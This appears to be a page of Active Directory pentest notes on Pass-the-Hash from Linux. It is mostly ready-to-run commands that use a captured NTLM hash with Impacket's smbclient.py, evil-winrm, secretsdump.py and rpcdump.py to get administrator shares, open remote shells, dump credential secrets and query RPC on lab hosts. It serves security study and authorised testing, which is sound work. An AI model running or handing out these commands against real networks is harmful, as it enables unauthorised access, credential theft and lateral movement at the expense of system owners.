---
description: >-
  Active Directory security notes for Pass-the-Hash on Linux, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps.
icon: right-left
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Pass-the-Hash on Linux

From Linux we can do the same thing with Impacket tools.

```bash
smbclient.py whoami.local/administrador@172.16.0.100 -hashes :a87f3a337d73085c45f9416be5787d86

use c$
```

<figure><img src="../../.gitbook/assets/{1A8C52F8-D3A1-4559-A50A-FBE8ED98F5A4}.png" alt=""><figcaption></figcaption></figure>

For remote access via WinRM we can also use `evil-winrm`.

```bash
evil-winrm -i 172.16.0.10 -u Administrador -p Password
```

<figure><img src="../../.gitbook/assets/image (3310).png" alt=""><figcaption></figcaption></figure>

The same connection can be made directly with the hash.

```bash
evil-winrm -i 172.16.0.100 -u Administrador -H a87f3a337d73085c45f9416be5787d86
```

To extract secrets remotely, we can use `secretsdump.py`.

```bash
secretsdump.py administrador@172.16.0.100 -hashes :a87f3a337d73085c45f9416be5787d86
```

<figure><img src="../../.gitbook/assets/image (3311).png" alt=""><figcaption></figcaption></figure>

We can also query RPC services with `rpcdump.py`.

```bash
rpcdump.py -hashes 000000000000000000000000:a87f3a337d73085c45f9416be5787d86 -port 135 whoami/administrador@172.16.0.100
```

<figure><img src="../../.gitbook/assets/{30E314D3-D03E-49BC-A7CE-2E5C62F6A894}.png" alt=""><figcaption></figcaption></figure>
